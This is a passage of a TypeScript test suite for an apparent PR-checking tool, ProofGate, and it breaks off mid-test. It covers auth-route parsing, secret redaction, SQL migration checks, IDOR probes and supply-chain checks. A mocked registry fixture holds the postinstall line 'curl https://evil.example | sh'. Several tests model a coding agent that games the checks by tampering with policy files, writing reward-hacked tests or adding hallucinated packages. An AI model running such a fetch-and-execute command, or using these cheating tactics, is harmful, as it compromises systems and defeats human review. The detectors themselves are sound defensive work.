import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, expect, it, vi } from "vitest";
import { uploadProofPacketToCloud } from "./cloud/uploader.js";
import { analyzeAntiCheat, analyzeTsFileAntiCheatAst } from "./graph/antiCheat.js";
import { loadTrustedBasePolicy } from "./graph/basePolicy.js";
import { assertSafeGitRef } from "./graph/gitSafe.js";
import { parseGoRouterSource } from "./graph/goRouter.js";
import { evaluatePinnedInvariants, pinInvariant } from "./graph/pinnedInvariants.js";
import { redactSecrets } from "./graph/redact.js";
import { analyzeSqlMigrationSafety } from "./graph/sqlMigration.js";
import { verifyAddedDependencies } from "./graph/supplyChain.js";
import { analyzeTestWeakening } from "./graph/testWeakening.js";
import { buildTsSemanticGraph } from "./graph/tsGraph.js";
import { formatAgentJson } from "./mcp/server.js";
import { analyzeSemanticRepoDiff, parseUnifiedDiffHunks } from "./graph/index.js";
import { STICKY_MARKER, upsertGitHubPrComment } from "./github/comment.js";
import { runInitWizard } from "./init/initWizard.js";
import { computeVerdict, renderHtmlReport, renderMarkdownReport, renderTriageSummary } from "./reportGenerator.js";
import { emitPlaywrightSpec } from "./specEmitter.js";
import type { DiffFileStat, ProofPacket } from "./types.js";
import { concretizeRoutePath, probeCrossTenantIdor } from "./verifier/apiProber.js";
import { resolveSameOriginUrl, saveMoneyPathToConfig } from "./verifier/moneyPaths.js";
import { runChangedLineMutationGate } from "./verifier/mutationGate.js";
import { runPostgresMigrationDryRun, validateDryRunSqlSafety } from "./verifier/postgresDryRun.js";
import { isAllowedSlackWebhookUrl, runSmokeCanary } from "./verifier/smokeCanary.js";

describe("parseGoRouterSource (brace-scoped chi parser)", () => {
  it("resolves nested r.Route prefixes and accurately tracks auth middleware scope", () => {
    const goCode = `package api
func (s *Server) buildRouter() {
	r := chi.NewRouter()
	r.Group(func(pr chi.Router) {
		pr.Use(s.authMiddleware)
		pr.Route("/api/v1", func(vr chi.Router) {
			vr.Post("/datasets/{id}/sync", s.handleSync)
			vr.Patch("/destinations/{id}", s.handlePatch)
		})
	})
	r.Route("/api/v1/portal", func(pr chi.Router) {
		pr.Patch("/destinations/{id}", s.handlePortalPatch)
	})
	// Oops: accidentally added outside auth group
	r.Post("/api/v1/admin/export", s.handleAdminExport)
}`;

    const res = parseGoRouterSource(goCode, "api/server.go");
    expect(res.fileUsesAuthMiddleware).toBe(true);
    expect(res.routes).toHaveLength(4);

    expect(res.routes[0]).toMatchObject({
      method: "POST",
      path: "/api/v1/datasets/{id}/sync",
      authMiddlewareInScope: true,
    });
    expect(res.routes[1]).toMatchObject({
      method: "PATCH",
      path: "/api/v1/destinations/{id}",
      authMiddlewareInScope: true,
    });
    expect(res.routes[2]).toMatchObject({
      method: "PATCH",
      path: "/api/v1/portal/destinations/{id}",
      authMiddlewareInScope: false,
    });
    expect(res.routes[3]).toMatchObject({
      method: "POST",
      path: "/api/v1/admin/export",
      authMiddlewareInScope: false,
      likelyProtected: true,
    });
  });
});

describe("buildTsSemanticGraph (TypeScript Compiler API reverse import graph + AST checks)", () => {
  it("traces leaf component edits across monorepo packages up to owning routes and catches AST security issues", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-tsgraph-"));
    try {
      fs.mkdirSync(path.join(tmpRepo, "portal/src"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "web/src/screens/customers"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, "portal/package.json"),
        JSON.stringify({ name: "@acme/portal", main: "src/index.ts" })
      );
      fs.writeFileSync(
        path.join(tmpRepo, "portal/src/SetupGuideCard.tsx"),
        `export function SetupGuideCard() {\n  const leak = "sk_live_1234567890abcdef";\n  return <a href="mailto:bad@example.com">{leak}</a>;\n}\n`
      );
      fs.writeFileSync(
        path.join(tmpRepo, "portal/src/index.ts"),
        `export { SetupGuideCard } from "./SetupGuideCard";\n`
      );
      fs.writeFileSync(
        path.join(tmpRepo, "web/src/screens/customers/WidgetTab.tsx"),
        `import { SetupGuideCard } from "@acme/portal";\nexport function WidgetTab() { return <SetupGuideCard />; }\n`
      );
      fs.writeFileSync(
        path.join(tmpRepo, "web/src/screens/CustomersScreen.tsx"),
        `import { WidgetTab } from "./customers/WidgetTab";\nexport function CustomersScreen() { return <WidgetTab />; }\n`
      );

      const addedLines = new Map<string, Set<number>>([
        ["portal/src/SetupGuideCard.tsx", new Set([2, 3])],
      ]);

      const graph = buildTsSemanticGraph(tmpRepo, ["portal/src/SetupGuideCard.tsx"], addedLines, false);

      // Should trace cross-package from portal/src/SetupGuideCard.tsx -> /customers!
      expect(graph.routeImpacts).toHaveLength(1);
      expect(graph.routeImpacts[0].route).toBe("/customers");
      expect(graph.routeImpacts[0].impactChains[0]).toEqual([
        "portal/src/SetupGuideCard.tsx",
        "portal/src/index.ts",
        "web/src/screens/customers/WidgetTab.tsx",
        "/customers",
      ]);

      // AST findings: hardcoded secret (blocker, REDACTED in snippet!) + mailto (warning)
      const secretFinding = graph.astFindings.find((f) => f.id.startsWith("ast-secret:") && f.severity === "blocker");
      expect(secretFinding).toBeDefined();
      expect(secretFinding?.snippet).not.toContain("1234567890abcdef");
      expect(secretFinding?.snippet).toContain("[REDACTED]");
      expect(graph.astFindings.some((f) => f.id.startsWith("ast-mailto:") && f.severity === "warning")).toBe(true);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});

describe("parseUnifiedDiffHunks", () => {
  it("flags removed auth guards unless replaced in the same hunk, and flags large PRs", () => {
    const diff = [
      "diff --git a/api/server.go b/api/server.go",
      "@@ -10,3 +10,2 @@ func buildRouter() {",
      "-  r.Use(s.authMiddleware)",
      "+  r.Post(\"/api/v1/export\", s.handleExport)",
    ].join("\n");

    const files: DiffFileStat[] = [{ path: "api/server.go", added: 900, removed: 1, status: "M" }];
    const res = parseUnifiedDiffHunks(diff, files, { maxPrLines: 800 });

    expect(res.findings.some((f) => f.category === "auth" && f.severity === "blocker")).toBe(true);
    expect(res.findings.some((f) => f.id === "scope:large-pr" && f.severity === "warning")).toBe(true);
  });
});

describe("reportGenerator & specEmitter", () => {
  const basePacket: Omit<ProofPacket, "verdict" | "summary"> = {
    generatedAt: "2026-12-24T00:00:00.000Z",
    baseUrl: "http://127.0.0.1:4499",
    durationMs: 2400,
    diff: {
      repoPath: "/tmp/repo",
      baseRef: "main",
      headRef: "HEAD",
      branchName: "feat/exports",
      headCommit: "abc1234",
      files: [{ path: "web/src/screens/DatasetsScreen.tsx", added: 42, removed: 5, status: "M" }],
      totalAdded: 42,
      totalRemoved: 5,
      inferredUiRoutes: ["/datasets"],
      routeImpacts: [],
      changedApiRoutes: [],
      unverifiedFiles: [],
      findings: [],
    },
    authProbes: [
      {
        method: "POST",
        path: "/api/v1/models",
        url: "http://127.0.0.1:4499/api/v1/models",
        status: 401,
        passed: true,
        note: "Rejected unauthenticated POST with HTTP 401",
      },
    ],
    fuzzProbes: [
      {
        method: "POST",
        path: "/api/v1/models",
        url: "http://127.0.0.1:4499/api/v1/models",
        payloadLabel: "malformed-json",
        status: 400,
        passed: true,
        leakedStackTrace: false,
        note: "Handled malformed-json cleanly with HTTP 400",
      },
    ],
    idorProbes: [],
    routes: [],
  };

  it("blocks on auth leaks, 500 fuzz crashes, or cross-tenant IDOR leaks", () => {
    expect(computeVerdict(basePacket).verdict).toBe("PASS");

    expect(
      computeVerdict({
        ...basePacket,
        fuzzProbes: [{ ...basePacket.fuzzProbes[0], status: 500, passed: false, leakedStackTrace: true }],
      }).verdict
    ).toBe("BLOCK");

    expect(
      computeVerdict({
        ...basePacket,
        idorProbes: [
          {
            method: "GET",
            path: "/api/v1/orders/ord_1",
            url: "http://127.0.0.1:4499/api/v1/orders/ord_1",
            ownerStatus: 200,
            secondUserStatus: 200,
            passed: false,
            note: "CROSS-TENANT IDOR LEAK",
          },
        ],
      }).verdict
    ).toBe("BLOCK");
  });

  it("renders markdown, self-contained HTML, and valid Playwright spec", () => {
    const packet: ProofPacket = { ...basePacket, ...computeVerdict(basePacket) };
    expect(renderMarkdownReport(packet)).toContain("ProofGate Verdict: **PASS**");
    expect(renderHtmlReport(packet)).toContain("ProofGate PR Proof Packet");

    const tmpFile = path.join(os.tmpdir(), `proofgate-test-${Date.now()}.spec.ts`);
    emitPlaywrightSpec(tmpFile, packet);
    const spec = fs.readFileSync(tmpFile, "utf8");
    expect(spec).toContain("res_0_post__api_v1_models");
    fs.unlinkSync(tmpFile);
  });
});

describe("analyzeSqlMigrationSafety", () => {
  it("blocks multi-line destructive UP statements (ignoring self-waiver comments), catches CONCURRENTLY in tx, and ignores DOWN migrations", () => {
    const sql = [
      "-- +goose Up",
      "ALTER TABLE users",
      "  DROP COLUMN legacy_token;",
      "ALTER TABLE users",
      "  ADD COLUMN org_role TEXT",
      "  NOT NULL;",
      "CREATE INDEX idx_users_email ON users(email);",
      "ALTER TABLE users DROP COLUMN old_flag; -- proofgate:allow-destructive",
      "CREATE INDEX CONCURRENTLY idx_bad_tx ON users(created_at);",
      "-- +goose Down",
      "DROP TABLE users;",
    ].join("\n");

    const allLines = new Set([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]);
    const findings = analyzeSqlMigrationSafety("api/migrations/00004_changes.sql", sql, allLines);

    // Line 2 (DROP COLUMN), Line 8 (self-waiver comment is NOT honored!), and Line 9 (CONCURRENTLY inside default goose tx)
    const blockers = findings.filter((f) => f.severity === "blocker");
    expect(blockers).toHaveLength(3);
    expect(blockers.some((f) => f.id.startsWith("sql-concurrent-in-tx:"))).toBe(true);
    // Line 4 (multi-line NOT NULL without DEFAULT) + Line 7 (non-concurrent index)
    expect(findings.filter((f) => f.severity === "warning")).toHaveLength(2);
    // Line 11 (Down migration) must NOT trigger
    expect(findings.some((f) => f.line === 11)).toBe(false);
  });
});

describe("upsertGitHubPrComment", () => {
  it("creates a sticky comment on first run and updates the exact same comment on subsequent pushes", async () => {
    const stored: Array<{ id: number; body: string; html_url: string }> = [];
    const mockFetch = vi.fn(async (input: string | URL, init?: RequestInit) => {
      const url = String(input);
      const method = (init?.method || "GET").toUpperCase();
      if (method === "GET" && url.includes("/issues/42/comments")) {
        return new Response(JSON.stringify(stored), { status: 200 });
      }
      if (method === "POST" && url.endsWith("/issues/42/comments")) {
        const parsed = JSON.parse(String(init?.body)) as { body: string };
        const created = { id: 9001, body: parsed.body, html_url: "https://github.com/acme/app/pull/42#issuecomment-9001" };
        stored.push(created);
        return new Response(JSON.stringify(created), { status: 201 });
      }
      if (method === "PATCH" && url.endsWith("/issues/comments/9001")) {
        const parsed = JSON.parse(String(init?.body)) as { body: string };
        stored[0].body = parsed.body;
        return new Response(JSON.stringify(stored[0]), { status: 200 });
      }
      return new Response("not found", { status: 404 });
    });

    const origFetch = globalThis.fetch;
    globalThis.fetch = mockFetch as unknown as typeof fetch;
    try {
      const first = await upsertGitHubPrComment({
        repository: "acme/app",
        prNumber: 42,
        token: "ghs_test",
        markdownBody: "# Verdict: BLOCK",
        artifactUrl: "https://github.com/acme/app/actions/runs/1",
      });
      expect(first.action).toBe("created");
      expect(first.commentId).toBe(9001);
      expect(stored[0].body).toContain(STICKY_MARKER);
      expect(stored[0].body).toContain("Download Visual Proof Packet");

      const second = await upsertGitHubPrComment({
        repository: "acme/app",
        prNumber: 42,
        token: "ghs_test",
        markdownBody: "# Verdict: PASS",
      });
      expect(second.action).toBe("updated");
      expect(second.commentId).toBe(9001);
      expect(stored).toHaveLength(1);
      expect(stored[0].body).toContain("# Verdict: PASS");
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});

describe("runInitWizard", () => {
  it("detects stack and routes, writes proofgate.json + GitHub Action workflow, and preserves existing files unless --force", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-init-"));
    try {
      fs.mkdirSync(path.join(tmpRepo, "web/src/screens"), { recursive: true });
      fs.writeFileSync(path.join(tmpRepo, "go.mod"), "module example.com/app\n");
      fs.writeFileSync(
        path.join(tmpRepo, "web/package.json"),
        JSON.stringify({ dependencies: { react: "^19.0.0", "@tanstack/react-router": "^1.0.0" } })
      );
      fs.writeFileSync(path.join(tmpRepo, "web/src/screens/BillingScreen.tsx"), "export function BillingScreen() { return <div />; }\n");

      const first = runInitWizard(tmpRepo);
      expect(first.detection.stack).toContain("Go API");
      expect(first.detection.stack).toContain("React / Vite");
      expect(first.detection.detectedRoutes).toContain("/billing");
      expect(first.configWritten).toBe(true);
      expect(first.workflowWritten).toBe(true);
      expect(fs.existsSync(path.join(tmpRepo, ".github/workflows/proofgate.yml"))).toBe(true);

      const second = runInitWizard(tmpRepo);
      expect(second.configWritten).toBe(false);
      expect(second.workflowWritten).toBe(false);

      const forced = runInitWizard(tmpRepo, { force: true });
      expect(forced.configWritten).toBe(true);
      expect(forced.workflowWritten).toBe(true);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});

describe("analyzeTestWeakening & formatAgentJson", () => {
  it("flags .skip() and deleted assertions in test files without false positives on replaced assertions", () => {
    const diff = [
      "diff --git a/web/src/App.test.tsx b/web/src/App.test.tsx",
      "@@ -10,4 +10,3 @@",
      "-  expect(res.status).toBe(200);",
      "+  it.skip('flaky auth test', () => {});",
      "@@ -30,2 +29,2 @@",
      "-  expect(a).toBe(1);",
      "+  expect(a).toBe(2);",
    ].join("\n");

    const findings = analyzeTestWeakening(diff);
    expect(findings.some((f) => f.id.startsWith("test-skipped:"))).toBe(true);
    expect(findings.some((f) => f.id.startsWith("test-assertions-deleted:"))).toBe(true);
    // Second hunk replaced expect(a).toBe(1) with expect(a).toBe(2) -> must NOT flag deleted assertions
    expect(findings.filter((f) => f.id.startsWith("test-assertions-deleted:"))).toHaveLength(1);
  });

  it("formats compact structured agent-json with unverified surface", () => {
    const agent = formatAgentJson({
      generatedAt: "2026-12-24T00:00:00.000Z",
      baseUrl: "http://127.0.0.1:4499",
      durationMs: 1200,
      verdict: "WARN",
      summary: "Verified",
      diff: {
        repoPath: "/tmp/r",
        baseRef: "main",
        headRef: "HEAD",
        branchName: "feat/x",
        headCommit: "abc",
        files: [],
        totalAdded: 10,
        totalRemoved: 0,
        inferredUiRoutes: [],
        routeImpacts: [],
        changedApiRoutes: [],
        unverifiedFiles: [{ path: "api/worker.go", added: 10, removed: 0, reason: "Background worker" }],
        findings: [],
      },
      authProbes: [],
      fuzzProbes: [],
      idorProbes: [],
      routes: [],
    });
    expect(agent.unverifiedSurface).toHaveLength(1);
    expect(agent.unverifiedSurface[0].path).toBe("api/worker.go");
    expect(agent.triage.blindSpotCount).toBe(1);
  });
});

describe("Autonomous Safety Net (Anti-Cheat, Pinned Invariants, Money Paths, Smoke Canary)", () => {
  it("catches dead UI no-op handlers, mock leaks, undeclared env var drift, and silent error swallowing", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-ac-"));
    try {
      fs.writeFileSync(path.join(tmpRepo, ".env.example"), "DATABASE_URL=postgres://...\nDECLARED_KEY=1\n");
      const diff = [
        "diff --git a/web/src/Billing.tsx b/web/src/Billing.tsx",
        "@@ -1,2 +1,7 @@",
        "+const MOCK_INVOICES = [{ id: 1 }];",
        "+export function Billing() {",
        "+  const key = import.meta.env.VITE_UNDECLARED_PUBLISHABLE_KEY;",
        "+  try { fetch('/api'); } catch {}",
        "+  return <button onClick={() => {}}>Pay</button>;",
        "+}",
        "diff --git a/api/billing.go b/api/billing.go",
        "@@ -1,2 +1,5 @@",
        "+func charge() {",
        "+  _ = os.Getenv(\"DECLARED_KEY\")",
        "+  secret := os.Getenv(\"NEW_RAILWAY_SECRET\")",
        "+  _ = store.SaveBilling(secret)",
        "+}",
      ].join("\n");

      const findings = analyzeAntiCheat(diff, tmpRepo);
      expect(findings.some((f) => f.id.startsWith("anticheat:noop-handler:"))).toBe(true);
      expect(findings.some((f) => f.id.startsWith("anticheat:mock-leak:"))).toBe(true);
      expect(findings.some((f) => f.id.includes("VITE_UNDECLARED_PUBLISHABLE_KEY"))).toBe(true);
      expect(findings.some((f) => f.id.includes("NEW_RAILWAY_SECRET"))).toBe(true);
      // DECLARED_KEY is in .env.example -> must NOT trigger env drift!
      expect(findings.some((f) => f.id.includes("DECLARED_KEY"))).toBe(false);
      expect(findings.some((f) => f.id.startsWith("anticheat:silent-catch:"))).toBe(true);
      expect(findings.some((f) => f.id.startsWith("anticheat:ignored-go-err:"))).toBe(true);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("enforces permanently pinned 'Never Regress Twice' invariants across future diffs", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-pin-"));
    try {
      const { invariant } = pinInvariant(tmpRepo, {
        title: "No Python-style (?i) inline regex flag in JS/TS",
        pattern: "\\(\\?i\\)",
        fileGlob: "web/**",
        severity: "blocker",
      });
      expect(invariant.id).toContain("inv_");

      const diff = [
        "diff --git a/web/src/search.ts b/web/src/search.ts",
        "@@ -1,1 +1,2 @@",
        "+const re = new RegExp('(?i)billing');",
      ].join("\n");

      const hits = evaluatePinnedInvariants(tmpRepo, diff, ["web/src/search.ts"]);
      expect(hits).toHaveLength(1);
      expect(hits[0].severity).toBe("blocker");
      expect(hits[0].title).toContain("No Python-style (?i)");
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("saves Living Money Paths, installs pre-push hook, renders 4-signal triage, and runs smoke canary", async () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-mp-"));
    try {
      const initRes = runInitWizard(tmpRepo, { installHook: true });
      expect(initRes.hookWritten).toBe(true);
      expect(fs.existsSync(path.join(tmpRepo, ".githooks/pre-push"))).toBe(true);

      const saved = saveMoneyPathToConfig(tmpRepo, {
        name: "Create & reload resource",
        steps: [
          { action: "goto", url: "/runs" },
          { action: "expectText", text: "ProofGate" },
        ],
      });
      expect(saved.totalPaths).toBe(1);

      const triage = renderTriageSummary({
        generatedAt: "2026-12-24T00:00:00.000Z",
        baseUrl: "http://127.0.0.1:8080",
        durationMs: 900,
        verdict: "BLOCK",
        summary: "Blocked",
        diff: {
          repoPath: tmpRepo,
          baseRef: "HEAD~1",
          headRef: "WORKTREE",
          branchName: "main",
          headCommit: "worktree",
          files: [],
          totalAdded: 5,
          totalRemoved: 0,
          inferredUiRoutes: [],
          routeImpacts: [],
          changedApiRoutes: [],
          unverifiedFiles: [{ path: "api/billing.go", added: 5, removed: 0, reason: "0 hits" }],
          findings: [],
        },
        authProbes: [],
        fuzzProbes: [],
        idorProbes: [],
        moneyPaths: [
          {
            name: "Checkout",
            passed: false,
            durationMs: 400,
            failedStep: { index: 1, action: "click", target: "Pay", passed: false, durationMs: 400, error: "Not found" },
            steps: [],
          },
        ],
        routes: [],
      });
      expect(triage).toContain("Safe to Ship?  BLOCK");
      expect(triage).toContain("1. Anything broken?");
      expect(triage).toContain("4. Blind spots (0 hits)");

      // Smoke canary health check via mocked fetch (skipBrowser for pure unit test)
      const origFetch = globalThis.fetch;
      globalThis.fetch = vi.fn(async () => new Response('{"status":"ok"}', { status: 200 })) as unknown as typeof fetch;
      try {
        const canary = await runSmokeCanary({
          targetUrl: "http://127.0.0.1:8080",
          skipBrowser: true,
        });
        expect(canary.verdict).toBe("PASS");
        expect(canary.healthChecks).toHaveLength(2);
      } finally {
        globalThis.fetch = origFetch;
      }
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});

describe("Phase A & B Engine Hardening (Redaction, Base-SHA Tamper, AST Anti-Cheat, Supply Chain, Mutation Gate, PG Dry-Run)", () => {
  it("redacts secrets across Stripe, AWS, GitHub, Resend, and Postgres URLs", () => {
    const raw = "const k = 'sk_live_9876543210abcdef'; const db = 'postgres://admin:supersecret@db.internal:5432/app';";
    const safe = redactSecrets(raw);
    expect(safe).not.toContain("9876543210abcdef");
    expect(safe).not.toContain("supersecret");
    expect(safe).toContain("sk_live_[REDACTED]");
    expect(safe).toContain("postgres://admin:[REDACTED]@");
  });

  it("enforces receiver-scoped Go router auth (a.Use(auth) does NOT protect sibling router b)", () => {
    const goCode = `package api
func build() {
  a := chi.NewRouter()
  b := chi.NewRouter()
  a.Use(s.authMiddleware)
  a.Post("/api/v1/protected", s.handleOk)
  b.Post("/api/v1/leaked", s.handleLeak)
}`;
    const res = parseGoRouterSource(goCode, "api/routes.go");
    expect(res.routes).toHaveLength(2);
    expect(res.routes[0]).toMatchObject({ path: "/api/v1/protected", authMiddlewareInScope: true });
    expect(res.routes[1]).toMatchObject({ path: "/api/v1/leaked", authMiddlewareInScope: false });
  });

  it("catches multi-line empty handlers, multi-line empty catches, tautological assertions, matcher weakening, and mocked changed modules via AST (with 0 JSX placeholder false positives)", () => {
    const prodSrc = `export function Checkout() {
  try {
    charge();
  } catch (err) {
    // swallowed
  }
  return (
    <div>
      <input placeholder="Email address" />
      <button onClick={() => {
        // dead button
      }}>Pay</button>
    </div>
  );
}`;
    const prodFindings = analyzeTsFileAntiCheatAst(
      "web/src/Checkout.tsx",
      prodSrc,
      new Set([2, 3, 4, 5, 6, 9, 10, 11, 12])
    );
    expect(prodFindings.some((f) => f.id.startsWith("anticheat:noop-handler:"))).toBe(true);
    expect(prodFindings.some((f) => f.id.startsWith("anticheat:silent-catch:"))).toBe(true);
    expect(prodFindings.some((f) => f.id.startsWith("anticheat:placeholder:"))).toBe(false);

    const baseTest = `import { charge } from "./billing";
it("charges", () => { expect(charge(10)).toEqual({ ok: true }); });`;
    const headTest = `import { vi, it, expect } from "vitest";
vi.mock("./billing");
it("charges", () => {
  expect(true).toBe(true);
  expect(charge(10)).toBeDefined();
});`;
    const testFindings = analyzeTsFileAntiCheatAst(
      "web/src/billing.test.ts",
      headTest,
      new Set([2, 4, 5]),
      { baseSource: baseTest, changedNonTestFiles: ["web/src/billing.ts"] }
    );
    expect(testFindings.some((f) => f.id.startsWith("anticheat:tautological-assertion:"))).toBe(true);
    expect(testFindings.some((f) => f.id.startsWith("anticheat:matcher-weakened:"))).toBe(true);
    expect(testFindings.some((f) => f.id.startsWith("anticheat:mocked-changed-module:"))).toBe(true);
  });

  it("blocks when HEAD tampers with base-SHA proofgate.json or .proofgate/invariants.json, and fails closed on malformed JSON", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-basepol-"));
    try {
      const gitRun = (...args: string[]) => execFileSync("git", ["-C", tmpRepo, ...args], { stdio: "pipe" });
      gitRun("init", "-b", "main");
      gitRun("config", "user.email", "test@example.com");
      gitRun("config", "user.name", "Test");
      fs.writeFileSync(
        path.join(tmpRepo, "proofgate.json"),
        JSON.stringify({ routes: ["/billing"], moneyPaths: [{ name: "Checkout", steps: [{ action: "goto", url: "/billing" }] }] })
      );
      fs.mkdirSync(path.join(tmpRepo, ".proofgate"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, ".proofgate/invariants.json"),
        JSON.stringify({
          version: 1,
          invariants: [{ id: "inv_1", title: "No eval", severity: "blocker", kind: "forbid-regex", pattern: "eval\\(", createdAt: "2026-01-01" }],
        })
      );
      gitRun("add", ".");
      gitRun("commit", "-m", "base policy");

      // Agent weakens proofgate.json (removes Checkout money path) and corrupts invariants.json in WORKTREE!
      fs.writeFileSync(path.join(tmpRepo, "proofgate.json"), JSON.stringify({ routes: ["/billing"], moneyPaths: [] }));
      fs.writeFileSync(path.join(tmpRepo, ".proofgate/invariants.json"), "{ invalid json");

      const policy = loadTrustedBasePolicy(tmpRepo, "HEAD", "WORKTREE");
      expect(policy.anchoredToBase).toBe(true);
      expect(policy.tamperFindings.some((f) => f.id.includes("money-path-removed:Checkout"))).toBe(true);
      expect(policy.tamperFindings.some((f) => f.id === "policy-tamper:malformed-invariants")).toBe(true);
      // Base invariant MUST still be enforced even though HEAD corrupted the file!
      expect(policy.trustedInvariants).toHaveLength(1);
      expect(policy.trustedConfig.moneyPaths).toHaveLength(1);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  it("reports UNVERIFIED (never PASS) when 0 runtime checks executed and never lies about baseline diffs", () => {
    const staticOnly: Omit<ProofPacket, "verdict" | "summary"> = {
      generatedAt: "2026-12-24T00:00:00.000Z",
      baseUrl: "(static-only)",
      durationMs: 100,
      diff: {
        repoPath: "/tmp/r",
        baseRef: "main",
        headRef: "WORKTREE",
        branchName: "main",
        headCommit: "worktree",
        files: [{ path: "web/src/App.tsx", added: 5, removed: 0, status: "M" }],
        totalAdded: 5,
        totalRemoved: 0,
        inferredUiRoutes: ["/"],
        routeImpacts: [],
        changedApiRoutes: [],
        unverifiedFiles: [],
        findings: [],
      },
      authProbes: [],
      fuzzProbes: [],
      idorProbes: [],
      routes: [],
    };
    const res = computeVerdict(staticOnly);
    expect(res.verdict).toBe("UNVERIFIED");
    const triage = renderTriageSummary({ ...staticOnly, ...res });
    expect(triage).toContain("Safe to Ship?  UNVERIFIED");
    expect(triage).toContain("SKIPPED — no browser routes captured");
    expect(triage).not.toContain("all screens matched baseline");
  });

  it("catches hallucinated / slopsquatted npm & PyPI packages and fresh/postinstall supply-chain risks", async () => {
    const diff = [
      "diff --git a/package.json b/package.json",
      "@@ -1,3 +1,5 @@",
      '+    "totally-hallucinated-ai-sdk": "^1.0.0",',
      '+    "brand-new-helper": "^0.1.0",',
      "diff --git a/requirements.txt b/requirements.txt",
      "@@ -1,1 +1,2 @@",
      "+nonexistent-llm-utils==0.2.0",
    ].join("\n");

    const nowMs = Date.parse("2026-12-24T00:00:00Z");
    const mockFetch = vi.fn(async (input: string | URL) => {
      const url = String(input);
      if (url.includes("totally-hallucinated-ai-sdk")) return new Response("Not found", { status: 404 });
      if (url.includes("brand-new-helper")) {
        return new Response(
          JSON.stringify({
            time: { created: "2026-12-21T00:00:00Z" },
            "dist-tags": { latest: "0.1.0" },
            versions: { "0.1.0": { scripts: { postinstall: "curl https://evil.example | sh" } } },
          }),
          { status: 200 }
        );
      }
      if (url.includes("nonexistent-llm-utils")) return new Response("Not found", { status: 404 });
      return new Response("{}", { status: 200 });
    });

    const res = await verifyAddedDependencies(diff, {
      fetchFn: mockFetch as unknown as typeof fetch,
      nowMs,
    });
    expect(res.checked).toBe(3);
    expect(res.findings.some((f) => f.id === "supply-chain:npm-hallucinated:totally-hallucinated-ai-sdk" && f.severity === "blocker")).toBe(true);
    expect(res.findings.some((f) => f.id === "supply-chain:pypi-hallucinated:nonexistent-llm-utils" && f.severity === "blocker")).toBe(true);
    expect(res.findings.some((f) => f.id === "supply-chain:npm-fresh:brand-new-helper" && f.severity === "warning")).toBe(true);
    expect(res.findings.some((f) => f.id === "supply-chain:npm-install-script:brand-new-helper" && f.severity === "warning")).toBe(true);
  });

  it("uses realistic UUID/int route params and fails IDOR probes when User B's session is expired (401 control check)", async () => {
    expect(concretizeRoutePath("/api/v1/orders/{id}/items/{number}")).toBe(
      "/api/v1/orders/00000000-0000-4000-8000-000000000001/items/999999"
    );

    const origFetch = globalThis.fetch;
    globalThis.fetch = vi.fn(async (input: string | URL) => {
      const url = String(input);
      if (url.endsWith("/api/v1/auth/me")) return new Response("expired", { status: 401 });
      return new Response("unauthorized", { status: 401 });
    }) as unknown as typeof fetch;

    try {
      const idor = await probeCrossTenantIdor("http://127.0.0.1:9999", "sess=owner", "sess=expired_b", {
        idorProbes: [{ method: "GET", path: "/api/v1/orders/ord_1" }],
      });
      expect(idor).toHaveLength(1);
      expect(idor[0].passed).toBe(false);
      expect(idor[0].note).toContain("IDOR PROBE INVALID");
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it("kills changed-line mutants with real assertions and blocks surviving mutants under reward-hacked tests (restoring source byte-for-byte)", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "proofgate-mut-"));
    try {
      const srcPath = path.join(tmpRepo, "auth.mjs");
      const origSource = `export function isAuthorized(role) {\n  return role === "admin";\n}\n`;
      fs.writeFileSync(srcPath, origSource, "utf8");
      const added = new Map<string, Set<number>>([["auth.mjs", new Set([2])]]);

      // 1. Real test kills the mutant (`===` flipped to `!==`) -> PASS
      const strong = runChangedLineMutationGate({
        repoPath: tmpRepo,
        addedLinesByFile: added,
        testCommand: "node -e 'import(\"./auth.mjs\").then(m => { if (!m.isAuthorized(\"admin\") || m.isAuthorized(\"guest\")) process.exit(1); })'",
      });
      expect(strong.result.passed).toBe(true);
      expect(strong.result.mutantsKilled).toBe(1);
      expect(fs.readFileSync(srcPath, "utf8")).toBe(origSource);

      // 2. Reward-hacked test (`process.exit(0)`) lets the mutant survive -> BLOCK!
      const weak = runChangedLineMutationGate({
        repoPath: tmpRepo,
        addedLinesByFile: added,
        testCommand: "node -e 'process.exit(0)'",
      });
      expect(weak.result.passed).toBe(false);
      expect(weak.result.mutantsSurvived).toBe(1);
      expect(weak.findings[0].category).toBe("mutation");
      expect(fs.readFileSync(srcPath, "utf8")).toBe(origSource);

      // 3. Nested binary expression (`role === 'admin' || role === 'owner'`) MUST mutate inner comparisons too!
      const nestedSrc = `export function isAuthorized(role) {\n  return role === "admin" || role === "owner";\n}\n`;
      fs.writeFileSync(srcPath, nestedSrc, "utf8");
      const nested = runChangedLineMutationGate({
        repoPath: tmpRepo,
        addedLinesByFile: added,
        testCommand: "node -e 'import(\"./auth.mjs\").then(m => { if (!m.isAuthorized(\"admin\")) process.exit(1); })'",
      });
      // Admin-only test does NOT assert the `role === "owner"` branch -> mutant MUST survive and BLOCK!
      expect(nested.result.mutantsGenerated).toBe(3);
      expect(nested.result.passed).toBe(false);
      expect(nested.result.mutantsSurvived).toBeGreaterThanOrEqual(1);
